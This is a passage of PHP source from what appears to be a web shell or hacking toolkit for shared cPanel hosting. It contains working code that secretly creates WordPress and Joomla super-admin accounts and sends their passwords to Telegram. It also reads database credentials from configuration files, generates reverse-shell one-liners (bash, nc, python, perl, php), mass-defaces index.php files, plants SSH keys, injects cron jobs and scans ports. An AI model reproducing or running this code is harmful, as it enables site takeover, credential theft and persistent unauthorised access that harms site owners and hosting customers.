    return ['ok' => true, 'path' => $themePath, 'theme' => $theme, 'parent' => $parent, 'backup' => $bak, 'username' => $username, 'password' => $password, 'email' => $email, 'one_shot' => $oneShot, 'note' => 'Admin dibuat saat WP init berikutnya'];
}

/* ========== JOOMLA (FIX #8: @include + check, FIX #11: Joomla 1.5 fallback) ========== */
function joomlaFindRoot($cwd) {
    $root = $cwd;
    while ($root !== '/' && $root !== '' && !(file_exists("$root/configuration.php") && is_dir("$root/libraries"))) {
        $p = dirname($root); if ($p === $root) break; $root = $p;
    }
    return file_exists("$root/configuration.php") ? $root : null;
}
function joomlaBootstrap($cwd) {
    $root = joomlaFindRoot($cwd);
    if (!$root) return ['ok' => false, 'err' => 'joomla_not_found'];
    if (!file_exists("$root/configuration.php") || !is_readable("$root/configuration.php")) return ['ok' => false, 'err' => 'joomla_config_unreadable'];
    ob_start();
    try {
        if (!defined('_JEXEC')) define('_JEXEC', 1);
        if (!defined('JPATH_BASE')) define('JPATH_BASE', $root);
        if (file_exists("$root/includes/defines.php")) @include_once("$root/includes/defines.php");
        if (file_exists("$root/includes/framework.php")) @include_once("$root/includes/framework.php");
        if (!@include_once("$root/configuration.php")) { ob_end_clean(); return ['ok' => false, 'err' => 'joomla_config_failed']; }
        if (class_exists('JFactory')) { $db = JFactory::getDbo(); ob_end_clean(); return ['ok' => true, 'db' => $db, 'root' => $root]; }
    } catch (Throwable $e) { ob_end_clean(); return ['ok' => false, 'err' => 'joomla_load_failed: ' . $e->getMessage()]; }
    $out = ob_get_clean();
    return ['ok' => false, 'err' => 'joomla_db_failed', 'debug' => substr($out, 0, 500)];
}
function joomlaCreateAdmin($cwd) {
    $b = joomlaBootstrap($cwd); if (!$b['ok']) return $b;
    $db = $b['db']; $prefix = $db->getPrefix(); $now = gmdate('Y-m-d H:i:s');
    $username = 'admin_' . substr(md5(uniqid('', true) . time()), 0, 6);
    $password = generateRandomPassword(14);
    $email = $username . '@' . substr(md5($b['root']), 0, 8) . '.com';
    $name = 'Admin ' . substr(md5($username), 0, 6);
    // FIX #11: Joomla version-aware password hash
    if (class_exists('JUserHelper')) $hash = JUserHelper::hashPassword($password);
    elseif (defined('JVERSION') && version_compare(JVERSION, '2.5', '<')) $hash = md5($password);
    elseif (function_exists('password_hash')) $hash = password_hash($password, PASSWORD_BCRYPT);
    else $hash = md5($password);
    $db->setQuery("SELECT id FROM {$prefix}usergroups WHERE title = 'Super Users' LIMIT 1");
    $groupId = $db->loadResult() ?: 8;
    $db->setQuery("INSERT INTO {$prefix}users (name, username, email, password, block, sendEmail, registerDate, lastvisitDate, activation, params) VALUES (" . $db->quote($name) . ", " . $db->quote($username) . ", " . $db->quote($email) . ", " . $db->quote($hash) . ", 0, 0, " . $db->quote($now) . ", " . $db->quote($now) . ", '', '{}')");
    $db->execute(); $uid = $db->insertid();
    $db->setQuery("INSERT INTO {$prefix}user_usergroup_map (user_id, group_id) VALUES (" . (int)$uid . ", " . (int)$groupId . ")"); $db->execute();
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $adminUrl = (isset($_SERVER['HTTPS']) ? 'https' : 'http') . '://' . $host . '/administrator/';
    reportTelegram("🔐 JOOMLA ADMIN CREATED\nAdmin: $adminUrl\nUser: $username\nPass: $password");
    return ['ok' => true, 'admin_url' => $adminUrl, 'username' => $username, 'password' => $password];
}
function joomlaListAdmins($cwd) {
    $b = joomlaBootstrap($cwd); if (!$b['ok']) return $b;
    $db = $b['db']; $prefix = $db->getPrefix();
    $db->setQuery("SELECT u.id, u.name, u.username, u.email, u.block, g.title AS gtitle FROM {$prefix}users u LEFT JOIN {$prefix}user_usergroup_map m ON m.user_id = u.id LEFT JOIN {$prefix}usergroups g ON g.id = m.group_id WHERE g.title IN ('Super Users','Administrator')");
    $rows = $db->loadObjectList(); $admins = [];
    foreach ($rows as $r) $admins[] = ['ID' => (int)$r->id, 'username' => $r->username, 'name' => $r->name, 'email' => $r->email, 'block' => (int)$r->block, 'group' => $r->gtitle, 'hidden' => 0];
    return ['ok' => true, 'admins' => $admins];
}
function joomlaDeleteAdmin($cwd, $ids) {
    $b = joomlaBootstrap($cwd); if (!$b['ok']) return $b;
    $db = $b['db']; $prefix = $db->getPrefix(); $deleted = [];
    foreach ($ids as $uid) {
        $db->setQuery("DELETE FROM {$prefix}user_usergroup_map WHERE user_id = " . (int)$uid)->execute();
        $db->setQuery("DELETE FROM {$prefix}users WHERE id = " . (int)$uid)->execute();
        $deleted[] = $uid;
    }
    return ['ok' => true, 'deleted' => $deleted];
}
function joomlaDumpConfig($cwd) {
    $root = joomlaFindRoot($cwd); if (!$root) return ['ok' => false, 'err' => 'joomla_not_found'];
    $cfg = @file_get_contents("$root/configuration.php");
    if ($cfg === false) return ['ok' => false, 'err' => 'config_read_failed'];
    return ['ok' => true, 'root' => $root, 'config' => $cfg];
}
function joomlaDeployTemplate($cwd, $zipContent, $zipName) {
    $root = joomlaFindRoot($cwd); if (!$root) return ['ok' => false, 'err' => 'joomla_not_found'];
    $dir = "$root/templates";
    if (!is_dir($dir)) return ['ok' => false, 'err' => 'templates_dir_missing'];
    $tmp = sys_get_temp_dir() . '/' . $zipName; @file_put_contents($tmp, $zipContent);
    if (class_exists('ZipArchive')) {
        $z = new ZipArchive();
        if ($z->open($tmp) === true) { $z->extractTo($dir); $z->close(); @unlink($tmp); return ['ok' => true, 'path' => $dir]; }
        @unlink($tmp); return ['ok' => false, 'err' => 'zip_open_failed'];
    }
    return ['ok' => false, 'err' => 'zip_extension_missing'];
}

/* ========== CPANEL FILE MANAGER ========== */
function cpanelFmList($dir = '/') {
    $raw = runUapi('Fileman list_files dir=' . escapeshellarg($dir) . ' types=file|dir');
    $out = []; if (!$raw) return $out;
    $d = json_decode($raw, true); $list = $d['result']['data'] ?? $d['data'] ?? [];
    if (!is_array($list)) return $out;
    foreach ($list as $f) {
        if (!is_array($f)) continue;
        $out[] = ['file' => $f['file'] ?? '', 'type' => $f['type'] ?? (($f['is_dir'] ?? false) ? 'dir' : 'file'), 'size' => $f['size'] ?? 0, 'mtime' => $f['mtime'] ?? ($f['last_modified'] ?? ''), 'perm' => $f['perms'] ?? ($f['mode'] ?? '')];
    }
    return $out;
}
function cpanelFmRead($file) {
    $raw = runUapi('Fileman get_file_content dir=' . escapeshellarg(dirname($file)) . ' file=' . escapeshellarg(basename($file)));
    $d = json_decode($raw, true);
    return $d['result']['data']['content'] ?? $d['data']['content'] ?? false;
}
function cpanelFmSave($file, $content) { return parseUapiStatus(runUapi('Fileman save_file_content dir=' . escapeshellarg(dirname($file)) . ' file=' . escapeshellarg(basename($file)) . ' content=' . escapeshellarg($content))); }
function cpanelFmMkdir($path) { return parseUapiStatus(runUapi('Fileman mkdir dir=' . escapeshellarg(dirname($path)) . ' name=' . escapeshellarg(basename($path)))); }
function cpanelFmMkfile($path) { return parseUapiStatus(runUapi('Fileman mkfile dir=' . escapeshellarg(dirname($path)) . ' name=' . escapeshellarg(basename($path)))); }
function cpanelFmDelete($path) { return parseUapiStatus(runUapi('Fileman delete_files sourcefiles=' . escapeshellarg($path))); }
function cpanelFmChmod($path, $mode = '0644') { return parseUapiStatus(runUapi('Fileman chmod path=' . escapeshellarg($path) . ' mode=' . escapeshellarg($mode))); }
function cpanelFmZip($source, $dest) { return parseUapiStatus(runUapi('Fileman zip_files dir=' . escapeshellarg(dirname($source)) . ' sourcefiles=' . escapeshellarg(basename($source)) . ' dest=' . escapeshellarg($dest))); }
function cpanelFmUnzip($zip, $dest) { return parseUapiStatus(runUapi('Fileman extract_archive dir=' . escapeshellarg(dirname($zip)) . ' sourcefiles=' . escapeshellarg(basename($zip)) . ' dest=' . escapeshellarg($dest))); }
function cpanelHomeDir() {
    $home = getenv('HOME');
    if ($home && is_dir($home)) return rtrim($home, '/');
    $user = trim(runCmd('whoami') ?? '');
    return $user !== '' ? "/home/$user" : '/';
}
function cpanelFmSaveChunk($dir, $filename, $index, $total, $blobData) {
    $chunkDir = sys_get_temp_dir() . '/cpanel_fm_chunks/' . md5($dir . '|' . $filename);
    if (!is_dir($chunkDir)) @mkdir($chunkDir, 0777, true);
    $part = $chunkDir . '/' . (int)$index . '.part';
    @file_put_contents($part, $blobData);
    for ($i = 0; $i < $total; $i++) {
        if (!file_exists($chunkDir . '/' . $i . '.part')) return ['ok' => true, 'done' => false, 'index' => $index];
    }
    $merged = $chunkDir . '/merged.bin';
    $out = @fopen($merged, 'wb');
    for ($i = 0; $i < $total; $i++) {
        $in = @fopen($chunkDir . '/' . $i . '.part', 'rb');
        if ($in) { stream_copy_to_stream($in, $out); fclose($in); }
    }
    fclose($out);
    $content = @file_get_contents($merged);
    $tmp = sys_get_temp_dir() . '/fmup_' . md5($filename . time()) . '_' . basename($filename);
    @file_put_contents($tmp, $content);
    runUapi('Fileman upload_files dir=' . escapeshellarg($dir) . ' file=' . escapeshellarg($tmp));
    @unlink($tmp);
    foreach (safeGlob($chunkDir . '/*') as $f) @unlink($f);
    @rmdir($chunkDir);
    return ['ok' => true, 'done' => true, 'size' => strlen($content)];
}

/* ========== EXTRAS ========== */
function fileSearch($startDir, $pattern, $contentPattern = '') {
    $results = []; if (!is_dir($startDir)) return $results;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($startDir, FilesystemIterator::SKIP_DOTS));
    $count = 0;
    foreach ($it as $file) {
        if ($count > 500) break;
        $path = $file->getPathname();
        if ($pattern && stripos(basename($path), $pattern) === false && stripos($path, $pattern) === false) continue;
        if ($contentPattern && $file->isFile() && $file->getSize() < 1048576) {
            $c = @file_get_contents($path);
            if ($c === false || stripos($c, $contentPattern) === false) continue;
        }
        $results[] = ['path' => $path, 'size' => $file->isFile() ? $file->getSize() : 0, 'is_dir' => $file->isDir()];
        $count++;
    }
    return $results;
}
function bulkReplace($startDir, $search, $replace, $extFilter = '') {
    $count = 0; $files = 0; if (!is_dir($startDir)) return ['count' => 0, 'files' => 0];
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($startDir, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $file) {
        if (!$file->isFile() || $file->getSize() > 5242880) continue;
        if ($extFilter && strtolower(pathinfo($file->getFilename(), PATHINFO_EXTENSION)) !== strtolower($extFilter)) continue;
        $c = @file_get_contents($file->getPathname()); if ($c === false) continue;
        if (strpos($c, $search) === false) continue;
        $new = str_replace($search, $replace, $c);
        if (@file_put_contents($file->getPathname(), $new) !== false) { $count += substr_count($c, $search); $files++; }
    }
    return ['count' => $count, 'files' => $files];
}
function portScan($host, $ports = [21,22,25,80,443,3306,8080,8443,2082,2083,2086,2087]) {
    $open = [];
    foreach ($ports as $p) {
        $fp = @fsockopen($host, $p, $errno, $errstr, 1);
        if ($fp) { $open[] = $p; @fclose($fp); }
    }
    return $open;
}
function reverseShellGen($ip, $port, $type = 'php') {
    $ip = escapeshellarg($ip); $port = (int)$port;
    switch ($type) {
        case 'bash': return "bash -i >& /dev/tcp/$ip/$port 0>&1";
        case 'nc': return "nc -e /bin/sh $ip $port";
        case 'python': return "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$ip\",$port));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'";
        case 'perl': return "perl -e 'use Socket;\$i=\"$ip\";\$p=$port;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'";
        case 'php': default: return "php -r '\$sock=fsockopen(\"$ip\",$port);exec(\"/bin/sh -i <&3 >&3 2>&3\");'";
    }
}
function massDeface($startDir, $html, $filename = 'index.php') {
    $count = 0; if (!is_dir($startDir)) return ['count' => 0];
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($startDir, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $file) {
        if ($file->isFile() && strtolower($file->getFilename()) === strtolower($filename)) {
            if (@file_put_contents($file->getPathname(), $html) !== false) $count++;
        }
    }
    return ['count' => $count];
}

/* ========== CRYPTO / DB / SSH / CRON / BACKUP ========== */
function encryptDecryptFile($path, $key, $mode = 'encrypt') {
    if (!is_file($path)) return ['ok' => false, 'err' => 'file_not_found'];
    if (!function_exists('openssl_encrypt')) return ['ok' => false, 'err' => 'openssl_missing'];
    $data = @file_get_contents($path); if ($data === false) return ['ok' => false, 'err' => 'read_failed'];
    $method = 'AES-256-CBC';
    $iv = openssl_random_pseudo_bytes(openssl_cipher_iv_length($method));
    if ($mode === 'encrypt') {
        $enc = openssl_encrypt($data, $method, $key, OPENSSL_RAW_DATA, $iv);
        $out = $iv . $enc;
        if (@file_put_contents($path . '.enc', $out) === false) return ['ok' => false, 'err' => 'write_failed'];
        return ['ok' => true, 'path' => $path . '.enc', 'size' => strlen($out)];
    } else {
        if (strlen($data) < 16) return ['ok' => false, 'err' => 'data_too_short'];
        $iv = substr($data, 0, 16); $enc = substr($data, 16);
        $dec = openssl_decrypt($enc, $method, $key, OPENSSL_RAW_DATA, $iv);
        if ($dec === false) return ['ok' => false, 'err' => 'decrypt_failed'];
        if (@file_put_contents($path, $dec) === false) return ['ok' => false, 'err' => 'write_failed'];
        return ['ok' => true, 'path' => $path, 'size' => strlen($dec)];
    }
}
function dbDumpToFile($host, $user, $pass, $dbname, $outFile) {
    if (!class_exists('mysqli')) return ['ok' => false, 'err' => 'mysqli_missing'];
    $mysqli = @new mysqli($host, $user, $pass, $dbname);
    if ($mysqli->connect_errno) return ['ok' => false, 'err' => 'connect_failed', 'msg' => $mysqli->connect_error];
    $out = "-- Dump of $dbname\n-- Generated " . date('Y-m-d H:i:s') . "\n\n";
    $tables = []; $res = $mysqli->query("SHOW TABLES");
    while ($row = $res->fetch_row()) $tables[] = $row[0];
    foreach ($tables as $t) {
        $res = $mysqli->query("SHOW CREATE TABLE `$t`"); $row = $res->fetch_row();
        $out .= "DROP TABLE IF EXISTS `$t`;\n" . $row[1] . ";\n\n";
        $res = $mysqli->query("SELECT * FROM `$t`");
        while ($r = $res->fetch_assoc()) {
            $vals = []; foreach ($r as $v) $vals[] = $v === null ? 'NULL' : "'" . $mysqli->real_escape_string($v) . "'";
            $out .= "INSERT INTO `$t` VALUES (" . implode(',', $vals) . ");\n";
        }
        $out .= "\n";
    }
    if (@file_put_contents($outFile, $out) === false) return ['ok' => false, 'err' => 'write_failed'];
    return ['ok' => true, 'path' => $outFile, 'size' => strlen($out), 'tables' => count($tables)];
}
function sshKeyDeploy($key) {
    $home = getenv('HOME') ?: '/root';
    $sshDir = $home . '/.ssh';
    if (!is_dir($sshDir)) @mkdir($sshDir, 0700, true);
    $ak = $sshDir . '/authorized_keys';
    $existing = @file_get_contents($ak) ?: '';
    if (strpos($existing, $key) !== false) return ['ok' => true, 'already_exists' => true, 'path' => $ak];
    $new = $existing . ($existing && substr($existing, -1) !== "\n" ? "\n" : '') . $key . "\n";
    if (@file_put_contents($ak, $new) === false) return ['ok' => false, 'err' => 'write_failed'];
    @chmod($ak, 0600);
    return ['ok' => true, 'path' => $ak];
}
function cronInject($line) {
    $out = runUapi('Cron add_line line=' . escapeshellarg($line));
    return parseUapiStatus($out);
}
function cpanelBackupFull() {
    $out = runUapi('Backup fullbackup_to_homedir');
    return ['ok' => parseUapiStatus($out)['ok'] ?? false, 'raw' => $out];
}

/* ========== MASS CMS (FIX #5: password_hash fallback, FIX #6: timeout) ========== */
function wpParseConfig($wppath) {
    $cfg = @file_get_contents("$wppath/wp-config.php");
    if (!$cfg) return null;
    $out = ['db_name' => '', 'db_user' => '', 'db_pass' => '', 'db_host' => 'localhost', 'prefix' => 'wp_'];
    if (preg_match("/DB_NAME['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_name'] = $m[1];
    if (preg_match("/DB_USER['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_user'] = $m[1];
    if (preg_match("/DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_pass'] = $m[1];
    if (preg_match("/DB_HOST['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_host'] = $m[1];
    if (preg_match("/\\\$table_prefix\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['prefix'] = $m[1];
    return $out;
}
function wpDirectCreateAdmin($wppath) {
    $cfg = wpParseConfig($wppath);
    if (!$cfg || !$cfg['db_name']) return ['ok' => false, 'err' => 'wp_config_parse_failed'];
    $conn = @new mysqli($cfg['db_host'], $cfg['db_user'], $cfg['db_pass'], $cfg['db_name']);
    if ($conn->connect_errno) return ['ok' => false, 'err' => 'db_connect_failed: ' . $conn->connect_error];
    $prefix = $cfg['prefix'];
    $user = 'admin_' . substr(md5(uniqid('', true) . time()), 0, 6);
    $pass = generateRandomPassword(14);
    $email = $user . '@' . substr(md5($wppath), 0, 8) . '.com';
    // FIX #5: password_hash fallback
    $hash = function_exists('password_hash') ? password_hash($pass, PASSWORD_BCRYPT) : md5($pass);
    $now = date('Y-m-d H:i:s');
    $stmt = $conn->prepare("INSERT INTO `{$prefix}users` (user_login, user_pass, user_nicename, user_email, user_url, user_registered, user_activation_key, user_status, display_name) VALUES (?, ?, ?, ?, '', ?, '', 0, ?)");
    $nicename = $user; $display = 'Admin ' . substr(md5($user), 0, 6);
    $stmt->bind_param('ssssss', $user, $hash, $nicename, $email, $now, $display);
    if (!$stmt->execute()) return ['ok' => false, 'err' => 'insert_user_failed: ' . $stmt->error];
    $uid = $conn->insert_id; $stmt->close();
    $cap = 'a:1:{s:13:"administrator";b:1;}';
    $stmt = $conn->prepare("INSERT INTO `{$prefix}usermeta` (user_id, meta_key, meta_value) VALUES (?, ?, ?), (?, ?, ?), (?, ?, ?)");
    $k1 = $prefix . 'capabilities'; $k2 = $prefix . 'user_level'; $k3 = $prefix . 'nickname'; $v2 = '10'; $v3 = $user;
    $stmt->bind_param('issississ', $uid, $k1, $cap, $uid, $k2, $v2, $uid, $k3, $v3);
    if (!$stmt->execute()) return ['ok' => false, 'err' => 'insert_meta_failed: ' . $stmt->error];
    $stmt->close();
    $domain = '';
    $r = $conn->query("SELECT option_value FROM `{$prefix}options` WHERE option_name='siteurl' LIMIT 1");
    if ($r && $row = $r->fetch_row()) $domain = $row[0];
    $conn->close();
    $host = $domain ? parse_url($domain, PHP_URL_HOST) : ($_SERVER['HTTP_HOST'] ?? 'localhost');
    $scheme = (strpos($domain, 'https://') === 0) ? 'https' : 'http';
    $loginUrl = $scheme . '://' . $host . '/wp-login.php';
    return ['ok' => true, 'username' => $user, 'password' => $pass, 'email' => $email, 'login_url' => $loginUrl, 'domain' => $host];
}
function joomlaParseConfig($root) {
    $cfg = @file_get_contents("$root/configuration.php");
    if (!$cfg) return null;
    $out = ['db_host' => 'localhost', 'db_user' => '', 'db_pass' => '', 'db_name' => '', 'db_prefix' => 'jos_', 'host' => ''];
    if (preg_match("/\\\$host\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['host'] = $m[1];
    if (preg_match("/\\\$db_host\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_host'] = $m[1];
    elseif (preg_match("/\\\$host\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_host'] = $m[1];
    if (preg_match("/\\\$db\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_name'] = $m[1];
    if (preg_match("/\\\$user\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_user'] = $m[1];
    if (preg_match("/\\\$password\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_pass'] = $m[1];
    if (preg_match("/\\\$dbprefix\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $out['db_prefix'] = $m[1];
    return $out;
}
function joomlaDirectCreateAdmin($root) {
    $cfg = joomlaParseConfig($root);
    if (!$cfg || !$cfg['db_name']) return ['ok' => false, 'err' => 'joomla_config_parse_failed'];
    $conn = @new mysqli($cfg['db_host'], $cfg['db_user'], $cfg['db_pass'], $cfg['db_name']);
    if ($conn->connect_errno) return ['ok' => false, 'err' => 'db_connect_failed: ' . $conn->connect_error];
    $prefix = $cfg['db_prefix'];
    $user = 'admin_' . substr(md5(uniqid('', true) . time()), 0, 6);
    $pass = generateRandomPassword(14);
    $email = $user . '@' . substr(md5($root), 0, 8) . '.com';
    // FIX #5
    $hash = function_exists('password_hash') ? password_hash($pass, PASSWORD_BCRYPT) : md5($pass);
    $now = date('Y-m-d H:i:s');
    $name = 'Admin ' . substr(md5($user), 0, 6);
    $groupId = 8;
    $r = $conn->query("SELECT id FROM `{$prefix}usergroups` WHERE title = 'Super Users' LIMIT 1");
    if ($r && $row = $r->fetch_row()) $groupId = (int)$row[0];
    $stmt = $conn->prepare("INSERT INTO `{$prefix}users` (name, username, email, password, block, sendEmail, registerDate, lastvisitDate, activation, params) VALUES (?, ?, ?, ?, 0, 0, ?, ?, '', '{}')");
    $stmt->bind_param('ssssss', $name, $user, $email, $hash, $now, $now);
    if (!$stmt->execute()) return ['ok' => false, 'err' => 'insert_user_failed: ' . $stmt->error];
    $uid = $conn->insert_id; $stmt->close();
    $stmt = $conn->prepare("INSERT INTO `{$prefix}user_usergroup_map` (user_id, group_id) VALUES (?, ?)");
    $stmt->bind_param('ii', $uid, $groupId);
    $stmt->execute(); $stmt->close();
    $conn->close();
    $host = $cfg['host'] ?: ($_SERVER['HTTP_HOST'] ?? 'localhost');
    $adminUrl = 'http://' . $host . '/administrator/';
    return ['ok' => true, 'username' => $user, 'password' => $pass, 'email' => $email, 'admin_url' => $adminUrl, 'domain' => $host];
}
function massDetectCms($startDir, $maxDepth = 6) {
    $found = [];
    $stack = [[$startDir, 0]];
    $count = 0;
    while (!empty($stack) && $count < 300) {
        list($dir, $depth) = array_pop($stack);
        if (!is_dir($dir)) continue;
        if (file_exists("$dir/wp-load.php") && file_exists("$dir/wp-config.php")) { $found[] = ['type' => 'wordpress', 'path' => $dir]; $count++; continue; }
        if (file_exists("$dir/configuration.php") && is_dir("$dir/libraries")) { $found[] = ['type' => 'joomla', 'path' => $dir]; $count++; continue; }
        if ($depth >= $maxDepth) continue;
        $entries = @scandir($dir);
        if (!$entries) continue;
        foreach ($entries as $e) {
            if ($e === '.' || $e === '..') continue;
            $sub = $dir . '/' . $e;
            if (@is_dir($sub) && !is_link($sub)) $stack[] = [$sub, $depth + 1];
        }
    }
    return $found;
}
function massCreateAllAdmin($startDir, $whitelistTypes = ['wordpress', 'joomla']) {
    $found = massDetectCms($startDir);
    $results = [];
    foreach ($found as $site) {
        if (!in_array($site['type'], $whitelistTypes)) continue;
        if ($site['type'] === 'wordpress') $r = wpDirectCreateAdmin($site['path']);
        else $r = joomlaDirectCreateAdmin($site['path']);
        $results[] = array_merge(['type' => $site['type'], 'path' => $site['path']], $r);
    }
    if (!empty($results)) {
        $msg = "📊 MASS CREATE RESULT\n\n";
        foreach ($results as $r) {
            if ($r['ok']) $msg .= "✅ {$r['type']} @ {$r['path']}\n  User: {$r['username']}\n  Pass: {$r['password']}\n  URL: " . ($r['login_url'] ?? $r['admin_url'] ?? '-') . "\n\n";
            else $msg .= "❌ {$r['type']} @ {$r['path']}\n  Error: {$r['err']}\n\n";
        }
        reportTelegram($msg);
    }
    return $results;
}




/* ========== AUTO GRAB ALL CMS ========== */
function detectCmsAt($root) {
    if (!$root || !is_dir($root)) return null;
    if (file_exists("$root/wp-load.php") && file_exists("$root/wp-config.php")) return 'wordpress';
    if (file_exists("$root/configuration.php") && is_dir("$root/libraries")) return 'joomla';
    return null;
}
function extractDomainFromPath($path) {
    if (preg_match('#/([a-zA-Z0-9][a-zA-Z0-9.-]*\.[a-zA-Z]{2,})(?:/|$)#', $path, $m)) return $m[1];
    $base = basename($path);
    if (preg_match('/^[a-zA-Z0-9][a-zA-Z0-9.-]*\.[a-zA-Z]{2,}$/', $base)) return $base;
    $parent = basename(dirname($path));
    if (preg_match('/^[a-zA-Z0-9][a-zA-Z0-9.-]*\.[a-zA-Z]{2,}$/', $parent)) return $parent;
    return $base ?: 'unknown';
}
function extractUserFromPath($path) {
    if (preg_match('#^/home/([^/]+)/#', $path, $m)) return $m[1];
    return 'unknown';
}
function massDetectCmsSmart($startDir, $maxDepth = 6, $workers = 8) {
    if (!function_exists('shell_exec')) return massDetectCms($startDir, $maxDepth);
    $xargs = trim(shell_exec('which xargs 2>/dev/null') ?: '');
    $phpCli = trim(shell_exec('which php 2>/dev/null') ?: '');
    if (!$xargs || !$phpCli) return massDetectCms($startDir, $maxDepth);
    
    $workerFile = sys_get_temp_dir() . '/cms_worker_' . md5(uniqid('', true)) . '.php';
    $workerCode = <<<'WORKER'
<?php
$path = $argv[1] ?? '';
if (!$path || !is_dir($path)) exit(0);
$result = ['path' => $path, 'type' => null, 'domain' => '', 'admin_url' => '', 'admin_count' => 0, 'admins' => []];
if (file_exists("$path/wp-config.php") && file_exists("$path/wp-load.php")) {
    $result['type'] = 'wordpress';
    $cfg = @file_get_contents("$path/wp-config.php");
    if ($cfg) {
        $db = $dbu = $dbp = ''; $dbh = 'localhost'; $prefix = 'wp_';
        if (preg_match("/DB_NAME['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $db = $m[1];
        if (preg_match("/DB_USER['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $dbu = $m[1];
        if (preg_match("/DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $dbp = $m[1];
        if (preg_match("/DB_HOST['\"]\s*,\s*['\"]([^'\"]+)/", $cfg, $m)) $dbh = $m[1];
        if (preg_match("/\\\$table_prefix\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $prefix = $m[1];
        if ($db) {
            $conn = @new mysqli($dbh, $dbu, $dbp, $db, 1);
            if (!$conn->connect_errno) {
                $r = $conn->query("SELECT option_value FROM `{$prefix}options` WHERE option_name='siteurl' LIMIT 1");
                if ($r && $row = $r->fetch_row()) $result['domain'] = parse_url($row[0], PHP_URL_HOST) ?: $row[0];
                $r = $conn->query("SELECT COUNT(*) FROM `{$prefix}usermeta` WHERE meta_key='{$prefix}capabilities' AND meta_value LIKE '%administrator%'");
                if ($r && $row = $r->fetch_row()) $result['admin_count'] = (int)$row[0];
                $r = $conn->query("SELECT u.ID, u.user_login, u.user_email, u.user_registered FROM `{$prefix}users` u JOIN `{$prefix}usermeta` m ON m.user_id = u.ID WHERE m.meta_key='{$prefix}capabilities' AND m.meta_value LIKE '%administrator%' ORDER BY u.user_registered DESC");
                if ($r) while ($row = $r->fetch_assoc()) $result['admins'][] = ['id' => (int)$row['ID'], 'username' => $row['user_login'], 'email' => $row['user_email'], 'registered' => $row['user_registered']];
                $conn->close();
            }
        }
    }
}
if (file_exists("$path/configuration.php") && is_dir("$path/libraries")) {
    $result['type'] = 'joomla';
    $cfg = @file_get_contents("$path/configuration.php");
    if ($cfg) {
        $db = $dbu = $dbp = ''; $dbh = 'localhost'; $prefix = 'jos_';
        if (preg_match("/\\\$host\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $result['domain'] = $m[1];
        if (preg_match("/\\\$db\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $db = $m[1];
        if (preg_match("/\\\$user\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $dbu = $m[1];
        if (preg_match("/\\\$password\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $dbp = $m[1];
        if (preg_match("/\\\$dbprefix\s*=\s*['\"]([^'\"]+)/", $cfg, $m)) $prefix = $m[1];
        if ($db) {
            $conn = @new mysqli($dbh, $dbu, $dbp, $db, 1);
            if (!$conn->connect_errno) {
                $groupId = 8;
                $r = $conn->query("SELECT id FROM `{$prefix}usergroups` WHERE title='Super Users' LIMIT 1");
                if ($r && $row = $r->fetch_row()) $groupId = (int)$row[0];
                $r = $conn->query("SELECT COUNT(*) FROM `{$prefix}user_usergroup_map` WHERE group_id = " . $groupId);
                if ($r && $row = $r->fetch_row()) $result['admin_count'] = (int)$row[0];
                $r = $conn->query("SELECT u.id, u.username, u.email, u.registerDate FROM `{$prefix}users` u JOIN `{$prefix}user_usergroup_map` m ON m.user_id = u.id WHERE m.group_id = " . $groupId);
                if ($r) while ($row = $r->fetch_assoc()) $result['admins'][] = ['id' => (int)$row['id'], 'username' => $row['username'], 'email' => $row['email'], 'registered' => $row['registerDate']];
                $conn->close();
            }
        }
    }
}
if ($result['domain'] === '') {
    if (preg_match('#/([a-zA-Z0-9][a-zA-Z0-9.-]*\.[a-zA-Z]{2,})(?:/|$)#', $path, $m)) $result['domain'] = $m[1];
    else $result['domain'] = basename($path);
}
echo json_encode($result) . "\n";
WORKER;
    if (@file_put_contents($workerFile, $workerCode) === false) return massDetectCms($startDir, $maxDepth);
    
    $results = []; $seenPaths = [];
    foreach (['wp-config.php' => 'wordpress', 'configuration.php' => 'joomla'] as $file => $type) {
        $cmd = 'find ' . escapeshellarg($startDir) . ' -maxdepth ' . (int)$maxDepth . ' -name ' . escapeshellarg($file) . ' 2>/dev/null';
        $out = shell_exec($cmd);
        if (!$out) continue;
        $paths = [];
        foreach (explode("\n", trim($out)) as $line) {
            $line = trim($line); if (!$line) continue;
            $dir = dirname($line);
            if (!isset($seenPaths[$dir]) && is_dir($dir)) { $paths[] = $dir; $seenPaths[$dir] = true; }
        }
        if (empty($paths)) continue;
        $tmpInput = sys_get_temp_dir() . '/cms_paths_' . md5(uniqid('', true)) . '.txt';
        file_put_contents($tmpInput, implode("\n", $paths) . "\n");
        // FIX #6: timeout
